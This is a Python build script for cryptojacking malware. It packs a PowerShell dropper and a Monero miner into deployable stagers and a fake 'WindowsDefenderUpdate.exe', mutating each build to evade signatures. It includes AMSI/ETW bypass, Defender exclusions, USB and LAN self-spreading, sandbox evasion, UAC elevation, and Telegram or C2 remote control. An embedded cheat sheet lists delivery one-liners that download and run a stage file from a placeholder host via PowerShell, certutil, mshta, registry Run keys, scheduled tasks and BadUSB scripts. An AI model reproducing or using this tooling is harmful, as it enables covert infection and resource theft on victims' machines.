#!/usr/bin/env python3
"""Cryptojack builder - compiles payload/dropper.ps1 into deployable artifacts."""
import argparse, base64, json, os, random, string, subprocess, sys

HERE = os.path.dirname(os.path.abspath(__file__))
TPL  = os.path.join(HERE, 'payload', 'dropper.ps1')
OUT  = os.path.join(HERE, 'build')
BUILD   = OUT
PAYLOAD = os.path.join(HERE, 'payload')

def b64(s): return base64.b64encode(s.encode('utf-8')).decode('ascii')

def build_cfg(a):
    cfg = {
        'appname': a.appname, 'minername': a.minername, 'pool': a.pool,
        # --- hardening toggles (all default on; see README) ---
        'msr': bool(a.msr), 'defenderExcl': bool(a.defender_excl),
        'screenshot': bool(a.screenshot), 'usbSpread': bool(a.usb_spread), 'usbName': a.usb_name,
        'minBattery': a.battery_min, 'tag': a.tag, 'panel': bool(a.panel), 'netSpread': bool(a.net_spread),
        'clearRivals': bool(a.clear_rivals), 'blockSleep': bool(a.block_sleep),
        'dnsTelemetry': bool(a.dns_telemetry), 'dnsDomain': a.dns_domain,
        'attentionPause': bool(a.attention_pause), 'keeper': bool(a.keeper),
        'sandboxSleep': bool(a.sandbox_sleep), 'sandboxDelay': a.sandbox_delay,
        'autoElevate': bool(a.auto_elevate),
        'pools': [a.pool] + (a.pools or []),
        'wallet': a.wallet, 'algo': a.algo, 'coin': a.coin, 'httpPort': a.http_port,
        'maxThreadsHint': a.threads, 'priority': a.priority, 'donateLevel': a.donate,
        'tick': a.tick, 'beaconEvery': a.beacon_every, 'taskEvery': a.task_every,
        'idleOnly': bool(a.idle_only), 'idleSeconds': a.idle_seconds,
        'acOnly': bool(a.ac_only), 'minBattery': a.min_battery,
        'maxTemp': a.max_temp, 'skipVm': bool(a.skip_vm), 'keepFiles': bool(a.keep_files),
        'hugePages': not a.no_hugepages, 'tls': bool(a.tls),
        'ua': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36',
        'mirrors': [
            'https://github.com/xmrig/xmrig/releases/download/v6.27.0/xmrig-6.27.0-windows-x64.zip',
            'https://ghproxy.net/https://github.com/xmrig/xmrig/releases/download/v6.27.0/xmrig-6.27.0-windows-x64.zip',
            'https://mirror.ghproxy.com/https://github.com/xmrig/xmrig/releases/download/v6.27.0/xmrig-6.27.0-windows-x64.zip',
        ],
        'tgToken': a.tg_token or '', 'tgChat': a.tg_chat or '',
        'c2': a.c2 or '', 'webhook': a.webhook or '',
        'gpuMode': a.gpu_mode, 'rigpass': a.rigpass or '', 'rigid': a.rigid or '', 'cudaUrl': a.cuda_url or '', 'gpuThreads': a.gpu_threads, 'gpuIntensity': a.gpu_intensity,
        'gpuWorksize': a.gpu_worksize, 'cudaBlocks': a.cuda_blocks,
        'cpuDisabled': bool(a.cpu_disabled), 'gpuCuda': bool(a.cuda_plugin),
        'updateUrl': a.update_url or '', 'updateEvery': a.update_every, 'ver': a.ver or _autover(), 'bootSettle': (not a.no_boot_settle), 'bootSettleSec': a.boot_settle, 'updateToken': a.update_token or '', 'stallRestarts': a.stall_restarts, 'autoTune': not a.no_auto_tune,
        'adaptive': bool(a.adaptive), 'adaptiveIdleFull': a.adaptive_idle_full,
        'adaptiveIdleLow': a.adaptive_idle_low, 'adaptiveCpuMax': a.adaptive_cpu_max,
        'adaptiveTempMax': a.adaptive_temp_max, 'jitter': a.jitter,
        'spoofPpid': bool(a.spoof_ppid), 'wmiPersist': bool(a.wmi_persist),
        'svcPersist': bool(a.svc_persist), 'amsiBypass': bool(a.amsi),
        'etwBypass': bool(a.etw), 'c2Signed': bool(a.c2_sign),
        'nicehash': bool(a.nicehash), 'gpuAffinity': bool(a.gpu_affinity),
        'cudaBfactor': a.cuda_bfactor, 'cudaBsleep': a.cuda_bsleep, 'poly': not a.no_poly, 'tgApi': a.tg_api or 'https://api.telegram.org',
    }
    if a.hours:
        _h = str(a.hours)
        if _h in ('-1-1', 'off'):
            _lo, _hi = '-1', '-1'
        elif _h.startswith('-') and _h.count('-') == 2:
            _lo, _hi = _h[1:].split('-', 1); _lo = '-' + _lo
        else:
            _lo, _hi = _h.split('-', 1)
        cfg['activeFrom'], cfg['activeTo'] = int(_lo), int(_hi)
    else:
        cfg['activeFrom'], cfg['activeTo'] = -1, -1
    return cfg


def build_patch_asm():
    """Compile payload/amspatch.cs -> bytes. Returns base64 or '' ."""
    cs = os.path.join(PAYLOAD, 'amspatch.cs')
    if not os.path.exists(cs):
        return ''
    out = os.path.join(BUILD, 'CjPatch.dll')
    if os.path.exists(out):
        try: os.remove(out)
        except Exception: pass
    cc = r'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe'
    if not os.path.exists(cc):
        cc = r'C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe'
    try:
        r = subprocess.run([cc, '/target:library', '/platform:x64', '/optimize+', '/nologo',
                            '/out:' + out, cs], capture_output=True, text=True, timeout=180)
        if r.returncode != 0 or not os.path.exists(out):
            print('  asm compile failed: ' + (r.stdout + r.stderr)[-300:])
            return ''
        raw = open(out, 'rb').read()
        print('  asm: CjPatch.dll %d bytes' % len(raw))
        return base64.b64encode(raw).decode()
    except Exception as e:
        print('  asm error: %s' % e)
        return ''



def emit_exe(poly):
    """Compile payload/launcher.cs -> single .exe with the payload as a resource.

    The payload is DEFLATE-compressed and passed via /resource:. String literals
    are avoided entirely because csc fails past ~16k of them with
    "No logical space left to create more user strings".
    """
    src = os.path.join(PAYLOAD, 'launcher.cs')
    if not os.path.exists(src):
        print('  exe: launcher.cs missing'); return ''
    cc = r'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe'
    if not os.path.exists(cc):
        cc = r'C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe'

    tmpcs = os.path.join(BUILD, '_launcher.cs')
    open(tmpcs, 'w', encoding='utf-8').write(open(src, encoding='utf-8').read())

    # payload.bin.gz  (raw deflate, streamed)
    import zlib
    res = os.path.join(BUILD, 'payload.bin.gz')
    co = zlib.compressobj(9, zlib.DEFLATED, -15)
    with open(res, 'wb') as fh:
        raw = poly.encode('utf-8')
        for k in range(0, len(raw), 1 << 20):
            fh.write(co.compress(raw[k:k + (1 << 20)]))
        fh.write(co.flush())

    out = os.path.join(BUILD, 'WindowsDefenderUpdate.exe')
    if os.path.exists(out):
        try: os.remove(out)
        except Exception: pass
    try:
        r = subprocess.run([cc, '/target:winexe', '/platform:x64', '/optimize+', '/nologo',
                            '/resource:' + res + ',payload.bin.gz',
                            '/out:' + out, tmpcs],
                           capture_output=True, text=True, timeout=300)
        if r.returncode != 0:
            print('  exe: ' + (r.stdout + r.stderr)[-300:]); return ''
        print('  exe: %s (%.2f MB)' % (os.path.basename(out), os.path.getsize(out) / 1048576))
        return out
    except Exception as e:
        print('  exe error: %s' % e); return ''


def render(cfg, seed=None, pkg_b64=''):
    tpl = open(TPL, encoding='utf-8').read()
    poly = tpl.replace('__CFG_B64__', b64(json.dumps(cfg, separators=(',', ':'))))
    # optional offline miner: xmrig zip baked in, so the victim never downloads it
    if pkg_b64:
        ch = [pkg_b64[i:i+8000] for i in range(0, len(pkg_b64), 8000)]
        block = "$PKG_B64 = ''\n" + "\n".join('$PKG_B64 += \'%s\'' % c for c in ch) + "\n"
    else:
        block = "$PKG_B64 = ''\n"
    poly = poly.replace('# __PKG_BLOCK__', block)
    poly = poly.replace('__SELF_B64__', b64(poly.replace('__SELF_B64__', '')))
    if cfg.get('poly', True):
        poly = polymorph(poly, seed)
    return poly

def loader(poly):
    enc = b64(poly)
    step, blobs = 3000, [enc[i:i+3000] for i in range(0, len(enc), 3000)]
    parts = "\n".join('  $b += "%s"' % c for c in blobs)
    # re-invoke the decoded script as its own process so -Mode/-Quiet bind properly
    return ("$ErrorActionPreference='SilentlyContinue'\n$b=''\n" + parts +
            "\n$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b))\n"
            "$env:CJ_MODE=$env:CJ_MODE\n"
            "IEX $s\n")


# ---------------------------------------------------------------- polymorph --
import hashlib as _hl

_VOW = "aeiou"
_CONS = "bcdfghjklmnpqrstvwxyz"


def _rand_ident(rng, n=10):
    return rng.choice(_CONS) + "".join(rng.choice(_CONS + _VOW) for _ in range(n - 1))


def _junk_lines(rng, count):
    """Semantically inert PowerShell: assignments never read, ops with no side effect."""
    out = []
    for _ in range(count):
        a, b = _rand_ident(rng), _rand_ident(rng)
        kind = rng.randint(0, 3)
        if kind == 0:
            out.append("$%s = %d" % (a, rng.randint(1, 99999)))
        elif kind == 1:
            out.append("$%s = $%s + %d" % (a, b, rng.randint(0, 99)))
        elif kind == 2:
            out.append("$%s = \"\"" % a)   # empty string, never used
        else:
            out.append("$%s = @()" % a)
    return out


def _split_strings(text, rng):
    """Split a long single-quoted literal into a concatenation.

    Very conservative on purpose: only lines containing EXACTLY two single
    quotes are touched, so we can never cut through a hash-literal expression
    like  'enabled' = $false  (splitting that yields  $fa' + 'lse  -> parse error).
    """
    out = []
    for line in text.split("\n"):
        stripped = line.lstrip()
        if (len(line) > 120 and line.count("'") == 2
                and not stripped.startswith("#") and rng.random() < 0.30):
            a, z = line.index("'"), line.rindex("'")
            lit = line[a + 1:z]
            if len(lit) > 60:
                mid = len(lit) // 2
                out.append(line[:a] + "'" + lit[:mid] + "' + '" + lit[mid:] + "'" + line[z + 1:])
                continue
        out.append(line)
    return "\n".join(out)


def polymorph(poly_src, seed=None):
    """Return a functionally identical but byte-different payload.

    - randomises the header comment block
    - injects inert junk assignments at random points
    - splits a few long literals into concatenations
    """
    rng = random.Random(seed)
    lines = poly_src.split("\n")

    # 1. junk injection (before the entry switch so nothing depends on it)
    anchor = None
    for i, ln in enumerate(lines):
        if ln.startswith("switch ($Mode)"):
            anchor = i
            break
    if anchor is not None:
        junk = _junk_lines(rng, rng.randint(6, 14))
        lines = lines[:anchor] + junk + lines[anchor:]

    body = "\n".join(lines)

    # 2. literal splitting
    body = _split_strings(body, rng)

    # 3. randomised banner
    tag = _rand_ident(rng, 6)
    banner = ("# {0} :: build {1} :: {2}\n"
              "# {3}\n").format(tag, _hl.sha256(body.encode()).hexdigest()[:12],
                                 rng.randint(100000, 999999), _rand_ident(rng, 12).upper())
    return banner + body


CMDS = r"""==========================================================================
 CRYPTOJACK - DELIVERY ONE-LINERS    (replace HOST)
==========================================================================

[1] FILELESS via hosted base64
  powershell -w hidden -nop -ep bypass -c "IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((iwr -UseBasicParsing 'http://HOST/stage.b64').Content)))"

[2] FILELESS via tiny stager
  powershell -w hidden -nop -ep bypass -c "$u='http://HOST/stage.ps1';IEX((iwr -UseBasicParsing $u).Content)"

[3] ENCODED COMMAND (-enc, paste into Run dialog / .lnk)
  powershell -w hidden -nop -ep bypass -enc <contents of poly.enc>

[4] USB / double-click  ->  run.bat (keep next to stage.ps1)

[5] certutil stager
  certutil -urlcache -split -f http://HOST/stage.ps1 %TEMP%\s.ps1 && powershell -w hidden -nop -ep bypass -f %TEMP%\s.ps1

[6] Registry Run (survives reboot)
  reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WinDefendSvc /t REG_SZ /d "powershell -w hidden -nop -ep bypass -c \"IEX((iwr -UseBasicParsing 'http://HOST/stage.ps1').Content)\"" /f

[7] Scheduled task every 10 min, hidden
  schtasks /create /tn WinDefendSvc /tr "powershell -w hidden -nop -ep bypass -c \"IEX((iwr -UseBasicParsing 'http://HOST/stage.ps1').Content)\"" /sc minute /mo 10 /f

[8] HTA / mshta stager
  mshta "javascript:var s=GetObject('script:http://HOST/stage.ps1');close();"

[9] Office macro / WScript
  CreateObject("Wscript.Shell").Run "powershell -w hidden -nop -ep bypass -f %TEMP%\stage.ps1", 0, False

[10] BadUSB / MalDuino W (DuckyScript)
  DELAY 1500
  GUI r
  DELAY 500
  STRING powershell -w hidden -nop -ep bypass -c "IEX((iwr -UseBasicParsing 'http://HOST/stage.ps1').Content)"
  ENTER

==========================================================================
 OPERATOR (once installed)
==========================================================================
 status : powershell -ep bypass -f "%APPDATA%\Microsoft\<appname>\<appname>.ps1" -Mode status
 stop   : powershell -ep bypass -f "%APPDATA%\Microsoft\<appname>\<appname>.ps1" -Mode kill
 files  : %APPDATA%\Microsoft\<appname>\     (hidden + system)
 kill a single tick: taskkill /F /IM <minername>   (watchdog restarts it)
==========================================================================
"""

def _autover():
    try:
        import subprocess as _sp
        return _sp.check_output(['git','rev-parse','--short','HEAD'],stderr=_sp.DEVNULL).decode().strip()
    except Exception:
        import time as _t
        return _t.strftime('%Y%m%d%H%M%S')


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--wallet', required=True)
    ap.add_argument('--pool', default='pool.supportxmr.com:3333')
    ap.add_argument('--pools', default=None, action='append',
                    help='extra failover pool url (repeatable), after --pool')
    ap.add_argument('--embed-miner', action='store_true',
                    help='bake the xmrig zip into the payload (needs no download on the victim)')
    ap.add_argument('--miner-zip', default=os.path.join(BUILD, 'xmrig.zip'),
                    help='path to xmrig zip used by --embed-miner')
    for flag, kw, hlp in [
        ('--msr', 'msr', 'load WinRing0 driver for MSR tweaks (+30-40 percent RandomX)'),
        ('--defender-excl', 'defender_excl', 'add Defender exclusions'),
        ('--clear-rivals', 'clear_rivals', 'kill competing miners'),
        ('--block-sleep', 'block_sleep', 'disable sleep/hibernate'),
        ('--dns-telemetry', 'dns_telemetry', 'DNS-based out-of-band beacon'),
        ('--attention-pause', 'attention_pause', 'pause while task manager is open'),
        ('--keeper', 'keeper', 'circular watchdog keeper'),
        ('--sandbox-sleep', 'sandbox_sleep', 'delay activation inside a sandbox'),
        ('--auto-elevate', 'auto_elevate', 'one-time UAC self-elevation'),
        ('--screenshot', 'screenshot', 'send a desktop screenshot on arrival'),
        ('--usb-spread', 'usb_spread', 'copy itself to removable drives'),
    ]:
        ap.add_argument(flag, dest=kw, action='store_true', default=True, help=hlp)
        ap.add_argument('--no-' + kw.replace('_', '-'), dest=kw, action='store_false',
                        help='disable ' + hlp)
    ap.add_argument('--usb-name', default='Documents', help='filename used when spreading')
    ap.add_argument('--hours', default='off', help='mining window HH-HH, e.g. 1-6 (default -1-1 = always)')
    ap.add_argument('--tag', default='', help='fleet group tag')
    ap.add_argument('--panel', dest='panel', action='store_true', default=True, help='loopback web panel')
    ap.add_argument('--no-panel', dest='panel', action='store_false')
    ap.add_argument('--net-spread', dest='net_spread', action='store_true', default=False, help='sweep LAN with WMI+SMB')
    ap.add_argument('--battery-min', type=int, default=40, help='pause below this battery percent')
    ap.add_argument('--dns-domain', default='', help='domain suffix for DNS telemetry')
    ap.add_argument('--sandbox-delay', type=int, default=0, help='seconds to idle in a sandbox')
    ap.add_argument('--algo', default='rx/0')
    ap.add_argument('--coin', default='monero')
    ap.add_argument('--appname', default='WinDefendSvc')
    ap.add_argument('--minername', default='RuntimeHost.exe')
    ap.add_argument('--threads', type=int, default=60)
    ap.add_argument('--priority', type=int, default=1)
    ap.add_argument('--donate', type=int, default=1)
    ap.add_argument('--http-port', type=int, default=18848)
    ap.add_argument('--tick', type=int, default=20)
    ap.add_argument('--beacon-every', type=int, default=30)
    ap.add_argument('--task-every', type=int, default=10)
    ap.add_argument('--idle-only', action='store_true')
    ap.add_argument('--idle-seconds', type=int, default=120)
    ap.add_argument('--ac-only', action='store_true')
    ap.add_argument('--min-battery', type=int, default=40)
    ap.add_argument('--max-temp', type=int, default=0)
    ap.add_argument('--skip-vm', action='store_true')
    ap.add_argument('--keep-files', action='store_true')
    ap.add_argument('--no-hugepages', action='store_true')
    ap.add_argument('--tls', action='store_true')
    ap.add_argument('--tg-token', default=None)
    ap.add_argument('--tg-chat', default=None)
    ap.add_argument('--c2', default=None)
    ap.add_argument('--webhook', default=None)
    ap.add_argument('--gpu-mode', default='auto', choices=['auto','off','cpu','opencl','cuda','hybrid'])
    ap.add_argument('--gpu-threads', type=int, default=0, help='0 = auto from VRAM')
    ap.add_argument('--gpu-intensity', type=int, default=0, help='0 = auto from VRAM')
    ap.add_argument('--gpu-worksize', type=int, default=0, help='0 = auto from VRAM')
    ap.add_argument('--cuda-blocks', type=int, default=0)
    ap.add_argument('--cpu-disabled', action='store_true')
    ap.add_argument('--cuda-plugin', action='store_true', help='also fetch xmrig-cuda plugin (63MB)')
    ap.add_argument('--update-url', default=None)
    ap.add_argument('--update-every', type=int, default=30)
    ap.add_argument('--ver', default=None)
    ap.add_argument('--boot-settle', type=int, default=600)
    ap.add_argument('--no-boot-settle', action='store_true')
    ap.add_argument('--update-token', default=None)
    ap.add_argument('--emit-exe', action='store_true', help='also compile a single .exe launcher')
    ap.add_argument('--stall-restarts', type=int, default=3)
    ap.add_argument('--tg-api', default=None, help='override Telegram API base (proxy/testing)')
    ap.add_argument('--no-poly', action='store_true', help='disable polymorphic mutation')
    ap.add_argument('--seed', type=int, default=None, help='deterministic poly seed')
    ap.add_argument('--adaptive', dest='adaptive', action='store_true', default=True, help='adaptive throttle (default on)')
    ap.add_argument('--no-adaptive', dest='adaptive', action='store_false')
    ap.add_argument('--adaptive-idle-full', type=int, default=300, help='idle secs before full power')
    ap.add_argument('--adaptive-idle-low', type=int, default=45, help='idle secs below which we throttle')
    ap.add_argument('--adaptive-cpu-max', type=int, default=35, help='cpu %% above which we throttle')
    ap.add_argument('--adaptive-temp-max', type=int, default=72, help='gpu/cpu temp above which we throttle')
    ap.add_argument('--jitter', type=int, default=40, help='beacon interval jitter %% (0=off)')
    ap.add_argument('--rigpass', default=None, help='pool password / worker')
    ap.add_argument('--rigid', default=None, help='pool rig-id')
    ap.add_argument('--nicehash', action='store_true', help='nicehash nonce/extranonce')
    ap.add_argument('--gpu-affinity', action='store_true', help='OpenCL amd affinity=KawPow')
    ap.add_argument('--cuda-url', default=None, help='override cuda plugin zip url')
    ap.add_argument('--cuda-bfactor', type=int, default=6)
    ap.add_argument('--cuda-bsleep', type=int, default=25)
    ap.add_argument('--no-spoof-ppid', dest='spoof_ppid', action='store_false', default=True, help='spawn miner via Start-Process instead of WMI')
    ap.add_argument('--no-wmi-persist', dest='wmi_persist', action='store_false', default=True)
    ap.add_argument('--no-svc-persist', dest='svc_persist', action='store_false', default=True)
    ap.add_argument('--no-amsi', dest='amsi', action='store_false', default=True)
    ap.add_argument('--etw', action='store_true', help='also patch EtwEventWrite (noisier to AV)')
    ap.add_argument('--c2-sign', dest='c2_sign', action='store_true', default=True, help='require HMAC-signed C2 (default on)')
    ap.add_argument('--no-c2-sign', dest='c2_sign', action='store_false')
    ap.add_argument('--c2-key', default=None, help='shared HMAC key for C2 signing')
    ap.add_argument('--no-auto-tune', action='store_true', help='disable VRAM-based GPU auto-tune')
    a = ap.parse_args()

    cfg  = build_cfg(a)
    asm  = build_patch_asm()
    if asm: cfg['asmB64'] = asm
    if a.c2_key: cfg['c2Key'] = a.c2_key
    pkg = ''
    if a.embed_miner:
        import base64 as _b64
        mz = a.miner_zip
        if not os.path.exists(mz):
            print('  embed-miner: package missing ->', mz); return
        _raw = open(mz, 'rb').read()
        pkg = _b64.b64encode(_raw).decode()
        print('  embed-miner: %d bytes (%.2f MB b64)' % (len(_raw), len(pkg)/1048576))
    poly = render(cfg, a.seed, pkg)
    if cfg.get('tgToken'):
        try:
            print('  tg: registering commands -> %s' % register_tg_commands(cfg['tgToken']))
        except Exception as e:
            print('  tg register error: %s' % e)
    os.makedirs(OUT, exist_ok=True)

    w = lambda n, d: open(os.path.join(OUT, n), 'w', encoding='utf-8', newline='').write(d)
    w('poly.ps1', poly)
    w('stage.ps1', loader(poly))
    w('stage.b64', b64(poly))
    w('poly.enc', base64.b64encode(poly.encode('utf-16-le')).decode())
    w('run.bat', '@echo off\r\npushd "%~dp0"\r\npowershell -w hidden -nop -ep bypass -f "%~dp0stage.ps1"\r\npopd\r\nexit /b\r\n')
    w('cmd.txt', CMDS)
    # minimal stager: downloads a hosted ps1 (used for HOST replacement)
    w('tiny.txt', "powershell -w hidden -nop -ep bypass -c \"$u='http://HOST/stage.ps1';IEX((iwr -UseBasicParsing $u).Content)\"\n")

    print('='*66); print(' CRYPTOJACK BUILD OK'); print('='*66)
    print(' appname  :', cfg['appname'])
    print(' pool     :', cfg['pool'])
    print(' wallet   :', cfg['wallet'][:18] + '...')
    print(' alog     :', cfg['algo'], '/', cfg['coin'])
    print(' gates    : idle=%s(%ss) ac=%s temp=%s hours=%s-%s vm=%s' % (
        cfg['idleOnly'], cfg['idleSeconds'], cfg['acOnly'], cfg['maxTemp'],
        cfg.get('activeFrom'), cfg.get('activeTo'), cfg['skipVm']))
    print(' tuning   : threads=%s%% prio=%s tick=%ss' % (cfg['maxThreadsHint'], cfg['priority'], cfg['tick']))
    print(' channel  : telegram=%s c2=%s update=%s' % (bool(cfg['tgToken']), bool(cfg['c2']), bool(cfg['updateUrl'])))
    print(' gpu      : mode=%s threads=%s cuda-plugin=%s cpu=%s' % (
        cfg['gpuMode'], cfg['gpuThreads'], cfg['gpuCuda'], 'off' if cfg['cpuDisabled'] else 'on'))
    if a.emit_exe:
        exe = emit_exe(poly)
        if exe:
            print(' exe      : %s (%s bytes)' % (os.path.basename(exe), format(os.path.getsize(exe), ',')))
    print('-'*66)
    for f in sorted(os.listdir(OUT)):
        print(' %-12s %9s bytes' % (f, format(os.path.getsize(os.path.join(OUT,f)), ',')))
    print('='*66)

def register_tg_commands(tok):
    """register the bot command list so /status etc appear in Telegram UI"""
    import urllib.request, urllib.parse
    cmds = [
        {"command": "status",    "description": "hashrate, gpu, gate"},
        {"command": "pause",     "description": "suspend miner"},
        {"command": "resume",    "description": "resume miner"},
        {"command": "stop",      "description": "kill miner process"},
        {"command": "start",     "description": "start miner"},
        {"command": "threads",   "description": "threads <5-100> percent"},
        {"command": "gpu",       "description": "gpu off|cpu|opencl|cuda|hybrid|auto"},
        {"command": "uninstall", "description": "remove everything"},
        {"command": "earnings",  "description": "estimated daily USD/XMR"},
        {"command": "pools",     "description": "list failover pools"},
        {"command": "help",      "description": "list commands"},
    ]
    body = json.dumps({"commands": cmds}).encode()
    req = urllib.request.Request(
        "https://api.telegram.org/bot%s/setMyCommands" % tok,
        data=body, headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return json.loads(r.read()).get("ok", False)
    except Exception as e:
        print("  tg register failed:", e)
        return False


if __name__ == '__main__':
    main()
